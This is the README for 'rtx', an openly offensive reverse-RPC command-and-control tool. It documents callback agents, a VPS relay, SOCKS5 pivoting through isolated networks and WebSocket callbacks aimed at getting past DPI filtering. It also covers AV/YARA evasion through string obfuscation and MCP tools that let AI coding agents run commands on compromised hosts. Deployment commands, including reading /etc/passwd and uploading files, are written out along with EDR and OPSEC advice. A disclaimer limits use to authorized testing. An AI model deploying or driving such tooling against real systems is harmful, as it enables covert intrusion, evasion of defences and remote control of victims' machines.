# rtx — AI Reverse RPC Remote Executor

**English | [中文](README_ZH.md)**

A **reverse-RPC remote executor** that lets your local AI / terminal operate on inner-network / isolated target machines (reachable only via deployed agents) as if they were local — run commands, read/write files, transfer data.

> ## ⚠️ Disclaimer
>
> This tool is **for authorized security testing / red-team exercises / CTF competitions / defensive security research and learning ONLY**.
> You must:
> - Obtain **explicit written authorization** from the target system owner beforehand;
> - Strictly comply with the authorized scope and applicable laws and regulations;
> - Bear full responsibility for any direct or indirect consequences of using this tool.
>
> The author is not responsible for any unauthorized use, misuse, or illegal activity. Do not use this tool for any unlawful purpose.
> If you do not agree with these terms, do not download, use, or distribute this tool.

## What problem does it solve?

When attacking multi-layer networks / isolated segments, your local machine often cannot reach the target directly — only already-deployed inner-network machines (jump hosts) can. The traditional approach is manually chaining `proxychains`, uploading tools, and shuttling files back and forth. rtx turns "execute on a remote machine" into a first-class capability:

```
Local (AI / brain)                VPS (relay server)               Inner-network target (agent)
  ├─ SSH tunnel → control API      ├─ accepts agent callbacks      ├─ reverse connection
  └─ rtxctl / rtx_* tools ──────▶  └─ task routing ──────────────▶ └─ native command execution
```

**Design highlights**:
- **Brain outside, executor inside**: API keys / model inference never land on the inner network; agents don't need outbound access to model APIs
- **Executor is a static binary (~5.4–6.7 MB depending on platform)**: Go standard library + vendored yamux (MPL-2.0), offline-reproducible build, cross-platform (Linux / Windows / macOS / ARM)
- **Reverse RPC**: agents dial out, punching through NAT and multi-hop tunnels, with automatic reconnection (random jitter)
- **Remote execution for AI**: agents act as AI execution endpoints — commands run on the target (`/bin/sh -c` on Unix; embedded busybox `sh -c` on Windows, falling back to `cmd /c`), results return locally
- **Built-in pivoting (v1.5, SOCKS5)**: multiplexed over the existing control connection (yamux) with the listener on the **controller** side — the target gains **no new listening port, no extra binary, no extra connection**; `socks5h` (remote DNS) so inner-network names resolve on the agent side; hosts without egress chain in via `rtx socks -expose` on the pivot (v1.6) + `-proxy socks5://<pivot>:1080 -tls -pin`

## Components

| Component | Description |
|---|---|
| `agent` | Executor: dials back to server, handles exec/read/write/list/info/upload/download/kill, background tasks (execbg/bgstatus/logtail/bgcancel) and SOCKS5 pivot tasks (socks/socksexpose); callbacks via TCP/TLS/ws/wss; Windows build embeds busybox (Unix-syntax exec) |
| `server` | Controller: agent registry + control HTTP API + task routing |
| `rtx` | CLI: dispatch tasks through the control API |
| `rtxctl` | Convenience wrapper: token management, default agent, enter/exit/connect (TUI node picker) |
| `rtx_ui.py` | Node connection picker (VS Code Remote-style TUI) |
| `rtx_mcp_server.py` | Claude Code / MCP client tools (rtx_ls/rtx_enter/rtx_exec/.../rtx_socks_up, 16 total) |

## Quick start

```bash
# Build (standard library + vendored yamux, builds offline)
go build -ldflags="-s -w" -trimpath -o bin/server ./cmd/server
go build -ldflags="-s -w" -trimpath -o bin/rtx ./cmd/rtx
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -ldflags="-s -w" -trimpath -o bin/agent-linux-amd64 ./cmd/agent

# 1. Start server on a public VPS (relay controller)
#    :9000 accepts agent callbacks (public — open in cloud security group)
#    --ctrl 127.0.0.1:9001 binds the control API to loopback only
RTX_TOKEN=<strong-random-token> ./server -l :9000 --ctrl 127.0.0.1:9001   # or -t (visible in ps) / -tf <file>

# 2. Local tunnel to the control API
ssh -N -f -L 9001:127.0.0.1:9001 root@<vps>

# 3. Deploy agent on the inner-network machine (single static file; prebuilt archives on GitHub Releases)
RTX_TOKEN=<token> ./agent-linux-amd64 -c <vps>:9000 -i <unique-host-name> -q
#   token delivery (most discreet first): RTX_TOKEN=<t> (recommended) > -tf <file> > -t <t> (shows up in ps cmdline)
#   any local user can read /proc/<pid>/cmdline ⇒ avoid -t in deployment scripts

# TLS channel (v1.1, recommended when agents dial the public server directly):
#   add -tls to server (auto-generates cert & prints pin fp); agent dials with -tls -pin <fp>
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -tls
RTX_TOKEN=<token> ./agent-linux-amd64 -c <vps>:9000 -i <name> -tls -pin <server-fp>

# WebSocket callback (v1.2, for HTTP-whitelist/DPI egress):
#   server: -wsl :19080 listens for ws; add -tls to make it wss; agent dials -c ws:// or -c wss://
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -wsl :19080
RTX_TOKEN=<token> ./agent -c ws://<vps>:19080 -i <name>                         # ws (plaintext)
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -wsl :19080 -tls      # wss
RTX_TOKEN=<token> ./agent -c wss://<vps>:19080 -i <name> -tls -pin <fp>         # wss (TLS)

# 4. Operate locally (rtxctl wraps token / default agent)
rtxctl connect          # TUI picker → enter an execution environment
rtxctl ls               # list online agents
rtxctl exec -cmd "whoami"
rtxctl read -path /etc/passwd
rtxctl upload -path /tmp/x -file ./local
```

### Long-running tasks & pivoting

`rtxctl` below assumes a default agent is set (`rtxctl use <agent>` or `rtxctl connect`); `rtx` needs `-ctrl` and `RTX_TOKEN` if called directly.

```bash
# Background tasks (Phase B) — long commands return a bg id immediately
rtxctl bgexec -cmd "<long-running-command>"      # prints a bg id
rtxctl bgstatus -bgid <bg-id> -limit 4096        # state + exit code + stdout/stderr tail
rtxctl bgcancel -bgid <bg-id>                    # kill the background process

# SOCKS5 pivot through an agent's network (listener on the controller side by default)
rtxctl socks -agent <id> -listen 127.0.0.1:1080
rtxctl socks -list
rtxctl socks -stop <mux>
# -expose moves the listener to the agent itself (only for reaching a host with no egress)
```

MCP equivalents: `rtx_bgexec` / `rtx_bgstatus` / `rtx_bgcancel` and `rtx_socks_up` (with `mode=ctrl|expose`) / `rtx_socks_down` / `rtx_socks_list`.

## Practical chain: local model + inner-network target + VPS relay (most common)

AI runs locally (keys/inference stay local), the target is on an inner network (only reachable by deployed agents), and a public VPS relays control. **Inference and control are two independent flows**: inference dials the public model API directly from local; control goes through the VPS relay (the VPS only runs the server — no model, no keys).

```
Local AI ──model API──▶ public (inference, not via VPS)
Local AI ─SSH tunnel─▶ VPS server ─▶ inner agent ─▶ target exec (control, via VPS)
```

### Setup (5 steps)

```bash
# 1) Run server on VPS (C2 relay) — open port 9000 in the cloud security group
TOKEN=$(openssl rand -hex 16)
RTX_TOKEN="$TOKEN" ./server-linux-amd64 -l :9000 --ctrl 127.0.0.1:9001 -tls   # or -wsl for ws/wss
# 2) Reach the control API from local
ssh -N -f -L 9001:127.0.0.1:9001 root@<vps>
# 3) Configure locally
rtxctl init --ctrl http://127.0.0.1:9001 --token "$TOKEN"
# 4) Deploy the agent on the inner-network target (single file, pick arch)
RTX_TOKEN="$TOKEN" ./agent -c <vps>:9000 -i <name> -tls -pin <server-fp> -q   # or -tf /root/.rtx_token
# 5) Operate from local (AI uses rtx_* tools / rtxctl against the inner machine)
rtxctl ls && rtxctl exec -cmd "whoami"
```

Agent callback mode by egress: **TCP** (default) / **TLS** (`-tls -pin`) / **ws|wss** (HTTP-whitelist/DPI, `-c ws://`); multi-hop inner networks can use rtx's own SOCKS5 pivot (`rtx socks -expose` on the pivot, then `-proxy socks5://<pivot>:1080 -tls -pin`) — Stowaway port delivery still works if that is already what you use. Windows agents embed busybox (Unix syntax).

### Troubleshooting
- `rtxctl ls` empty → check the local tunnel, VPS server, token
- agent offline → check inner-network egress to VPS, token, TLS pin
- model not working → unrelated to rtx; check local→model-API connectivity (independent flow)

## Remote reachability scenarios

- Local machine can't reach the target but an online agent can → deploy the agent on the reachable host; all AI operations are tunneled there
- **Target can reach your local machine directly (same VPN / you have a public IP) → no VPS needed**: run the server locally with `--ctrl 127.0.0.1:9001`, agent dials `-c <your-IP>:<port>`. Verify reachability from the **target side** (`nc -z`) — testing your own VPN/tun IP from the server host can give a false negative (see Security)
- Multi-layer inner networks → agents dial back via tunnel port-forwarding / SOCKS5 (`-proxy`)
- AI integration → Claude Code MCP (`rtx_mcp_server.py`), AI calls rtx_* tools to execute on agents

## Build artifacts

Six platform archives (stripped): darwin-amd64 / darwin-arm64 / linux-amd64 / linux-arm64 / windows-amd64 / windows-arm64. Each archive contains `agent` (~5.4–6.7 MB), `server` (~6.5–7.3 MB), `rtx` (~5.9–6.6 MB) and `PLATFORM.txt`.
(`-ldflags="-s -w"` + CGO=0 + standard library + vendored yamux; the yamux vendor in v1.5 grew the binaries, so the legacy "3MB" claim is stale)

## Security

- Control API is **not loopback-only by default**: `--ctrl` defaults to `:9001` (all interfaces) → always pass `--ctrl 127.0.0.1:9001` and access it via an SSH tunnel; never expose the control API
- Agent registration requires token authentication
- **TLS channel (v1.1)**: server `-tls` self-signed cert + agent `-tls -pin <fp>` certificate pinning
- **Static hardening (v1.1)**: neutral module path, XOR-obfuscated key strings, silenced flag help text (agent)
- Operational note: on EDR-monitored hosts, deploy agents through legitimate channels; kill and clean up residuals afterwards

### Operational OPSEC notes (empirically confirmed 2026-11, HTB Takeoff, local-machine-as-server)

- ⚠️ **Binding ctrl to 0.0.0.0 lets a compromised target hit your C2**: target root can read the token from the agent's `ps` cmdline AND dial back to the ctrl port → can control/kill your agents or pivot through your C2 into your network. Always bind 127.0.0.1 (empirically: target `nc -z <your-VPN-IP> <ctrl-port>` = REACHABLE, `curl` returns 404).
- **Use the `RTX_TOKEN` env var (or `-tf <file>`), not `-t`**: `-t` puts the token in the agent's `ps` command line (empirically visible in plaintext); systemd units should use `Environment=RTX_TOKEN=...` with no `-t` in ExecStart. `-tf` reads the token from a file (trimmed), so nothing lands in the cmdline either. Verified 2026-11-09: with `RTX_TOKEN`, `/proc/<pid>/cmdline` contains **no** 32-hex token.
- **Agent id must be unique per process**: the server registers by id, last writer wins; reusing an id makes the whole id appear offline after you kill any one process.
- **When cleaning up the channel's own processes via that channel, use explicit PIDs**: a broad `-f` pattern (e.g. `pkill -f rtxa`) matches the agent itself → exec timeout (self-DoS).
- **Verify reachability from the target side**: `nc <your-own-VPN/tun-IP>` from the server host can be a false negative (macOS doesn't loop back to its own tun IP); confirm from the agent side with `nc -z <server-IP> <port>`.
- **`lsof` before binding a port**: common ports (9000/8080) are often taken.

## Changelog

### v1.7.1 (2026-12)
- **Build script fix (no runtime change)**: `build_all.sh` printed a spurious `No such file or directory` for the two Windows archives — after `cd dist` its size lookup still used `../<name>.zip` (repository root); it now reads the current directory, and the final artifact listing is correct too. Binaries are rebuilt from the same source as v1.7.

### v1.7 (2026-12)
- **Static token file (`-tf <file>`)**: agent and server can read the token from a file (trimmed); precedence is **`-tf` > `-t` > `RTX_TOKEN`**, so deployments no longer need the token on the process command line (visible to other local users via `ps` / `/proc/<pid>/cmdline`). `-t` stays supported for compatibility.
- **Token handling aligned across tooling**: `rtxctl` and the MCP server pass the token via `RTX_TOKEN=` everywhere (never `-t`); README / README_ZH / AGENTS / CLAUDE updated accordingly.
- **Repo hygiene & rebuild**: local `.pi/` tool data is gitignored; 6-platform archives rebuilt (darwin/linux/windows × amd64/arm64) with no protocol change.

### v1.6 (2026-10)
- **N-hop chaining for no-egress hosts** (`rtx socks -expose`): a host with no route off its own segment can now be controlled **through the previous hop's SOCKS listener** with zero third-party tunneling tools. `-expose` makes the pivot agent listen **inside its own network** (`TaskSocksExpose`, served by the existing `internal/relay`), so the inner host can dial `-proxy socks5://<pivot>:1080`; `MCP rtx_socks_up` gained a `mode` parameter (`ctrl` | `expose`), tool count unchanged (16). Trade-off, documented rather than hidden: `-expose` is the **only** mode that opens a listening port on the target — bind it to the inner gateway/segment address (never `0.0.0.0`) and stop it with `rtx socks -stop <mux>` when done; the default controller-side listener stays at zero new ports.
- **Verified end-to-end in a real no-egress network** (docker `--internal`, TLS+pinning on every hop): the container could not reach 1.1.1.1 **or** the controller directly (`Network is unreachable`), yet its agent came online through the pivot's exposed SOCKS; a 3-hop fetch of an inner-network service returned HTTP 200 / 6,205,600 B / 1.91 s with a **byte-identical sha256** at both ends, while a direct attempt from the controller host timed out (000). The extra hop cost nothing measurable (2-hop 1.95–2.13 s vs 3-hop 1.11–1.76 s for the same file and server).
- **Cleartext guard proven in anger**: the first N-hop attempt was refused by rtx's own fail-closed guard (`-proxy` requires `-tls -pin`), which is exactly the intended behaviour for a chain whose intermediate hops can see plaintext.

### v1.5 (2026-10)
- **Native SOCKS5 pivoting** (`rtx socks` + 3 new MCP tools, 16 total): a yamux session is multiplexed over the existing control connection (`internal/link` adapts the message link to `net.Conn`), and each accepted local connection becomes one stream carrying a SOCKS5 conversation served by `internal/relay` on the agent. Because the **listener lives on the controller side**, the target gets no new listening port, no extra connection and no third-party binary; `socks5h` semantics are preserved (domains are resolved by the agent). Verified end-to-end with zero third-party tunneling tools: Mac → VPS controller → agent inside an isolated network → container.
- **Multi-hop chaining fix**: the `ws://` / `wss://` branch **completely bypassed `-proxy`** (measured: zero CONNECT on the SOCKS proxy while the agent still came online = silent failure; on a no-egress host it looked like an endless reconnect loop). `ws.Dial` was split into `HostPort` / `DialConn` so the agent can dial through the proxy first; TLS is then end-to-end through the pivot.
- **Cleartext guard (fail-closed)**: `-proxy` now requires `-tls -pin` and rejects `ws://` (the ws branch does not use `-tls`), so chained traffic can never be silently cleartext.
- **Auth**: `RTX_TOKEN` environment variable support in agent / server / rtx and `rtxctl`, so the token no longer shows up in the process command line; `-t` remains supported.
- **Dependency**: vendored `hashicorp/yamux` (MPL-2.0, LICENSE included). Builds stay offline-reproducible (`-mod=vendor`, verified with `GOPROXY=off`). Cost: agent binary +116 KB (+2.1%).
- **Regression guard**: `internal/link` keeps inbound data in bounded per-channel buffers and fails that channel loudly on overflow instead of back-pressuring the message loop — measured: while a yamux stream pushed 97 MB, control messages still answered in microseconds (1.23× idle p50 under a real 20 MB load over two WAN hops, zero timeouts).

### v1.4 (2026-09)
- **Async task execution (Phase A)**: the agent's message loop no longer blocks on a long `TaskExec` — `runTask` now runs in a goroutine and the main loop keeps `Recv`-ing, so a long compile/install/scan no longer makes the agent unresponsive to `rtx_read` / other `rtx_exec`. A `sync.Mutex` guards `link.Send` so concurrent results don't corrupt the 4-byte length-prefixed frames. No protocol change — server `dispatch` already routes results by `TaskID` (`pending sync.Map`), so out-of-order results are delivered correctly.
- **Background task primitives (Phase B)**: 4 new task types (protocol extension, backward compatible — old agents return "unknown task", no crash) for long-running jobs:
  - `execbg` — dispatch returns immediately with a bg id; exec runs in a goroutine; stdout/stderr stream into bounded `ringBuffer`s (256KB/64KB) so memory is capped and the 64MB proto cap can't be blown.
  - `bgstatus` — query state (running/done/failed) + exit code + stdout/stderr tail (default 4KB, `-limit` configurable).
  - `logtail` — tail-only variant for incremental polling.
  - `bgcancel` — kill the bg process; marks finished/exit=-1 immediately (no status-poll race).
  - MCP tools `rtx_bgexec` / `rtx_bgstatus` / `rtx_bgcancel`; `bgexec` returns instantly so the MCP layer stays responsive during long tasks.
- **Bug fixes**: `rtx_enter` utf-8 crash — rtxctl `$AG` immediately followed by a full-width paren `（` (U+FF08, 0xef..) glued the 0xef byte to the var name under `set -u`, firing `AG\xef: unbound variable` to stderr and breaking MCP's text-mode decode; brace-isolated as `${AG}`. `rtx_write` content path now base64-encodes before passing to rtxctl (agent `TaskWrite` expects base64, raw content caused "illegal base64 data"). `subprocess.run(encoding="utf-8", errors="replace")` defense-in-depth in the MCP server.
- **Full platform matrix**: prebuilt release archives for darwin/linux/windows × amd64/arm64, each containing agent + server + rtx.

### v1.3 (2026-09)
- **AI agent integration (Codex / Claude Code / OpenCode)**: out-of-the-box project configuration so any of the three coding agents can work in this repo and drive rtx agents:
  - `AGENTS.md` — shared project guide (architecture, build, conventions) read by **Codex** and **OpenCode**
  - `CLAUDE.md` — **Claude Code** project guide
  - `opencode.json` — **OpenCode** config: a `build` agent (auto-allows `go build`/`go vet`/`gofmt`/`git`) plus rtx MCP registration
  - Claude Code MCP is registered **globally** (user scope, `~/.claude.json`), so `rtx_*` tools are available in every project rather than only here
- **`rtx_mcp_server.py` added to the repo**: the stdio MCP server exposing `rtx_ls` / `rtx_enter` / `rtx_exec` / `rtx_read` / `rtx_write` / `rtx_list` / `rtx_upload` / `rtx_download` / `rtx_info` / `rtx_exit` (10 tools) was referenced by the docs but missing from the tree; it now ships with the project (stdlib only, no third-party deps).

### v1.2 (2026-09)
- **Self-contained WebSocket callback (`ws://` / `wss://`)**: agents masquerade as HTTP/WebSocket traffic without any extra tunnel tool on the target — pierces HTTP-whitelist/DPI egress; wss (WS over TLS, reusing `-tls -pin` cert pinning) provides encryption. Multi-hop inner networks can still layer Stowaway port delivery.
- **Windows agent embeds busybox**: run commands with **Unix syntax** on Windows targets (`ls`/`cat`/`grep`/`sed`/`wget`/pipes/`for` loops); paths use `C:/forward-slash` (`$TEMP` works) instead of low-level PowerShell/cmd; native Windows exes (`ipconfig`/`netstat`...) transparently run through busybox sh.
- **Execution semantics fix**: removed the bridge to the local Kali execution backend in `rtxctl` — agent commands always run in the agent's **native OS** (Unix=`/bin/sh` / Windows=busybox sh or cmd), no longer assuming Kali semantics; use the local Kali environment for Kali toolchains.

### v1.1 (2026-09)
- **TLS channel**: server `-tls` auto-generates a self-signed cert and prints its fingerprint (`pin(fp)`); agent dials with `-tls -pin <fp>` (certificate pinning against MITM/sniffing). Recommended when agents connect to the public server directly.
- **Static hardening** (reduce AV/YARA signature surface):
  - neutralized Go module path (no project identifier in binaries)
  - XOR-obfuscated key strings (shell path / error strings / protocol markers), decrypted at runtime
  - silenced flag help text
- **Docs**: added `README_EN.md`

### v1.0 (initial)
- Reverse-RPC executor: agent / server / rtx CLI / rtxctl / rtx_ui (TUI node picker)
- Multi-platform static binaries (linux/windows/darwin, amd64/arm64)

## Credits

- Thanks to [lanyi1998](https://github.com/lanyi1998) — the connection-picker UI of `rtxctl connect` is inspired by his [pi-remote](https://github.com/lanyi1998/pi-remote) project (the "Saved remote connections" interaction paradigm).

## License

MIT
